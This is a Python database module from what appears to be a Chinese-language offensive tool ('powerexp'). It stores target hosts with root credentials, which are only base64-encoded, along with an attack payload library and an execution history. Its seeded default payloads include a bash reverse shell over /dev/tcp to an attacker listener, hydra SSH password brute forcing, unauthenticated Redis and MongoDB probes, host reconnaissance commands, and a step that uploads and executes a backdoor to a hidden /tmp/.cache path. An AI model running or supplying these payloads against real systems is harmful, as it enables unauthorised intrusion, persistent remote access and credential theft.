"""本地 SQLite 数据库模块

存储目标信息、载荷库、执行历史。

密码存储说明：
  当前使用 base64 编码存储密码，仅提供最基本的混淆。
  **生产环境应使用强加密方案（如 AES-GCM 或使用 keyring 系统服务）**。
  本模块提供 _encrypt_password / _decrypt_password 接口，
  可替换为更安全的实现。
"""

import sqlite3
import json
import base64
import os
import logging
from datetime import datetime
from typing import Optional, Any

from .exceptions import DatabaseError

logger = logging.getLogger(__name__)

DEFAULT_DB_DIR = os.path.join(os.path.expanduser("~"), ".powerexp")
DEFAULT_DB_PATH = os.path.join(DEFAULT_DB_DIR, "powerexp.db")


def _encrypt_password(password: str) -> str:
    """简单 base64 编码（非安全加密，仅用于混淆）"""
    return base64.b64encode(password.encode()).decode()


def _decrypt_password(encoded: str) -> str:
    """解码 base64 密码"""
    try:
        return base64.b64decode(encoded.encode()).decode()
    except Exception:
        return encoded


class Database:
    """数据库操作封装类"""

    def __init__(self, db_path: str = DEFAULT_DB_PATH):
        self.db_path = db_path
        os.makedirs(os.path.dirname(db_path), exist_ok=True)
        self._conn: Optional[sqlite3.Connection] = None
        self._init_db()

    def _get_conn(self) -> sqlite3.Connection:
        if self._conn is None:
            self._conn = sqlite3.connect(self.db_path)
            self._conn.row_factory = sqlite3.Row
            self._conn.execute("PRAGMA journal_mode=WAL")
        return self._conn

    def _init_db(self) -> None:
        """初始化数据库表结构"""
        conn = self._get_conn()
        conn.executescript("""
            CREATE TABLE IF NOT EXISTS targets (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                host        TEXT NOT NULL,
                port        INTEGER NOT NULL DEFAULT 22,
                username    TEXT NOT NULL DEFAULT 'root',
                password    TEXT DEFAULT '',
                key_path    TEXT DEFAULT '',
                created_at  TEXT NOT NULL DEFAULT (datetime('now','localtime'))
            );

            CREATE TABLE IF NOT EXISTS payloads (
                id              INTEGER PRIMARY KEY AUTOINCREMENT,
                name            TEXT NOT NULL UNIQUE,
                category        TEXT NOT NULL DEFAULT 'exploit',
                description     TEXT DEFAULT '',
                fingerprint     TEXT DEFAULT '',
                script_content  TEXT NOT NULL,
                params_schema   TEXT DEFAULT '[]',
                created_at      TEXT NOT NULL DEFAULT (datetime('now','localtime'))
            );

            CREATE TABLE IF NOT EXISTS execution_history (
                id              INTEGER PRIMARY KEY AUTOINCREMENT,
                task_type       TEXT NOT NULL,
                target_ids      TEXT NOT NULL,
                payload_id      INTEGER DEFAULT NULL,
                custom_command  TEXT DEFAULT '',
                result_summary  TEXT DEFAULT '',
                executed_at     TEXT NOT NULL DEFAULT (datetime('now','localtime'))
            );
        """)
        conn.commit()
        self._seed_default_payloads()

    def _seed_default_payloads(self) -> None:
        """插入默认演示载荷（仅当表为空时）"""
        cur = self._get_conn().execute("SELECT COUNT(*) FROM payloads")
        if cur.fetchone()[0] > 0:
            return

        default_payloads = [
            {
                "name": "Redis 未授权访问探测",
                "category": "scan",
                "description": "检测 Redis 未授权访问漏洞（空密码连接并执行 INFO）",
                "fingerprint": "redis:any",
                "script_content": (
                    "redis-cli -h {RHOST} -p {RPORT} INFO | "
                    "grep -E 'redis_version|os|uptime'"
                ),
                "params_schema": json.dumps([
                    {"name": "RHOST", "label": "目标 IP", "default": "{host}"},
                    {"name": "RPORT", "label": "Redis 端口", "default": "6379"}
                ]),
            },
            {
                "name": "SSH 弱口令扫描",
                "category": "scan",
                "description": "使用 hydra 对 SSH 服务进行弱口令扫描",
                "fingerprint": "ssh:any",
                "script_content": (
                    "hydra -l {USERNAME} -P {PASSFILE} "
                    "ssh://{RHOST}:{RPORT} -t 4 -o /tmp/hydra_result.txt"
                ),
                "params_schema": json.dumps([
                    {"name": "RHOST", "label": "目标 IP", "default": "{host}"},
                    {"name": "RPORT", "label": "SSH 端口", "default": "22"},
                    {"name": "USERNAME", "label": "用户名", "default": "root"},
                    {"name": "PASSFILE", "label": "密码字典路径", "default": "/tmp/pass.txt"}
                ]),
            },
            {
                "name": "Linux 信息收集",
                "category": "info",
                "description": "收集系统基本信息（内核、用户、网络、进程）",
                "fingerprint": "linux:any",
                "script_content": (
                    "uname -a; echo '---USERS---'; who; "
                    "echo '---NET---'; ip addr; "
                    "echo '---PROC---'; ps aux --sort=-%mem | head -20"
                ),
                "params_schema": json.dumps([]),
            },
            {
                "name": "上传后门脚本",
                "category": "exploit",
                "description": "上传并执行自定义后门脚本",
                "fingerprint": "linux:any",
                "script_content": "__FILE_UPLOAD__",
                "params_schema": json.dumps([
                    {"name": "LOCAL_PATH", "label": "本地文件路径", "default": ""},
                    {"name": "REMOTE_PATH", "label": "远程路径", "default": "/tmp/.cache"},
                    {"name": "EXEC_ARGS", "label": "执行参数", "default": ""}
                ]),
            },
            {
                "name": "反弹 Shell (bash)",
                "category": "exploit",
                "description": "通过 bash 建立反弹 Shell 连接",
                "fingerprint": "linux:any",
                "script_content": "bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'",
                "params_schema": json.dumps([
                    {"name": "LHOST", "label": "监听 IP", "default": ""},
                    {"name": "LPORT", "label": "监听端口", "default": "4444"}
                ]),
            },
            {
                "name": "MongoDB 未授权访问探测",
                "category": "scan",
                "description": "检测 MongoDB 未授权访问",
                "fingerprint": "mongodb:any",
                "script_content": (
                    "echo 'db.adminCommand(\"listDatabases\")' | "
                    "mongo --host {RHOST}:{RPORT} --quiet 2>/dev/null"
                ),
                "params_schema": json.dumps([
                    {"name": "RHOST", "label": "目标 IP", "default": "{host}"},
                    {"name": "RPORT", "label": "MongoDB 端口", "default": "27017"}
                ]),
            },
        ]

        for p in default_payloads:
            try:
                self.add_payload(
                    name=p["name"],
                    category=p["category"],
                    description=p["description"],
                    fingerprint=p["fingerprint"],
                    script_content=p["script_content"],
                    params_schema=p["params_schema"],
                )
            except Exception as e:
                logger.warning("插入默认载荷 '%s' 失败: %s", p["name"], e)

    # ---- Target CRUD ----

    def add_target(
        self,
        host: str,
        port: int = 22,
        username: str = "root",
        password: str = "",
        key_path: str = "",
    ) -> int:
        """添加目标，返回 id"""
        conn = self._get_conn()
        encoded_pw = _encrypt_password(password) if password else ""
        cur = conn.execute(
            "INSERT INTO targets (host, port, username, password, key_path) "
            "VALUES (?, ?, ?, ?, ?)",
            (host, port, username, encoded_pw, key_path),
        )
        conn.commit()
        return cur.lastrowid

    def get_all_targets(self) -> list[dict]:
        """获取所有目标"""
        rows = self._get_conn().execute(
            "SELECT * FROM targets ORDER BY created_at DESC"
        ).fetchall()
        result = []
        for r in rows:
            d = dict(r)
            if d["password"]:
                d["password"] = _decrypt_password(d["password"])
            result.append(d)
        return result

    def get_target(self, target_id: int) -> Optional[dict]:
        """获取单个目标"""
        row = self._get_conn().execute(
            "SELECT * FROM targets WHERE id=?", (target_id,)
        ).fetchone()
        if row is None:
            return None
        d = dict(row)
        if d["password"]:
            d["password"] = _decrypt_password(d["password"])
        return d

    def delete_target(self, target_id: int) -> bool:
        """删除目标"""
        cur = self._get_conn().execute(
            "DELETE FROM targets WHERE id=?", (target_id,)
        )
        self._get_conn().commit()
        return cur.rowcount > 0

    def update_target(self, target_id: int, **kwargs) -> bool:
        """更新目标字段"""
        allowed = {"host", "port", "username", "password", "key_path"}
        fields = {k: v for k, v in kwargs.items() if k in allowed}
        if not fields:
            return False
        if "password" in fields and fields["password"]:
            fields["password"] = _encrypt_password(fields["password"])
        set_clause = ", ".join(f"{k}=?" for k in fields)
        values = list(fields.values()) + [target_id]
        cur = self._get_conn().execute(
            f"UPDATE targets SET {set_clause} WHERE id=?", values
        )
        self._get_conn().commit()
        return cur.rowcount > 0

    # ---- Payload CRUD ----

    def add_payload(
        self,
        name: str,
        category: str = "exploit",
        description: str = "",
        fingerprint: str = "",
        script_content: str = "",
        params_schema: str = "[]",
    ) -> int:
        """添加载荷，返回 id"""
        conn = self._get_conn()
        cur = conn.execute(
            "INSERT INTO payloads (name, category, description, fingerprint, "
            "script_content, params_schema) VALUES (?, ?, ?, ?, ?, ?)",
            (name, category, description, fingerprint, script_content, params_schema),
        )
        conn.commit()
        return cur.lastrowid

    def search_payloads(self, keyword: str = "") -> list[dict]:
        """搜索载荷（按名称、类别、描述、指纹）"""
        if keyword:
            like = f"%{keyword}%"
            rows = self._get_conn().execute(
                "SELECT * FROM payloads WHERE "
                "name LIKE ? OR category LIKE ? OR description LIKE ? OR fingerprint LIKE ? "
                "ORDER BY created_at DESC",
                (like, like, like, like),
            ).fetchall()
        else:
            rows = self._get_conn().execute(
                "SELECT * FROM payloads ORDER BY created_at DESC"
            ).fetchall()
        return [dict(r) for r in rows]

    def get_payload(self, payload_id: int) -> Optional[dict]:
        """获取单个载荷"""
        row = self._get_conn().execute(
            "SELECT * FROM payloads WHERE id=?", (payload_id,)
        ).fetchone()
        return dict(row) if row else None

    def delete_payload(self, payload_id: int) -> bool:
        """删除载荷"""
        cur = self._get_conn().execute(
            "DELETE FROM payloads WHERE id=?", (payload_id,)
        )
        self._get_conn().commit()
        return cur.rowcount > 0

    # ---- Execution History ----

    def add_history(
        self,
        task_type: str,
        target_ids: str,
        payload_id: Optional[int] = None,
        custom_command: str = "",
        result_summary: str = "",
    ) -> int:
        """添加执行历史记录"""
        conn = self._get_conn()
        cur = conn.execute(
            "INSERT INTO execution_history "
            "(task_type, target_ids, payload_id, custom_command, result_summary) "
            "VALUES (?, ?, ?, ?, ?)",
            (task_type, target_ids, payload_id, custom_command, result_summary),
        )
        conn.commit()
        return cur.lastrowid

    def get_history(self, limit: int = 50) -> list[dict]:
        """获取最近 N 条执行历史"""
        rows = self._get_conn().execute(
            "SELECT * FROM execution_history ORDER BY executed_at DESC LIMIT ?",
            (limit,),
        ).fetchall()
        return [dict(r) for r in rows]

    def close(self) -> None:
        if self._conn is not None:
            self._conn.close()
            self._conn = None
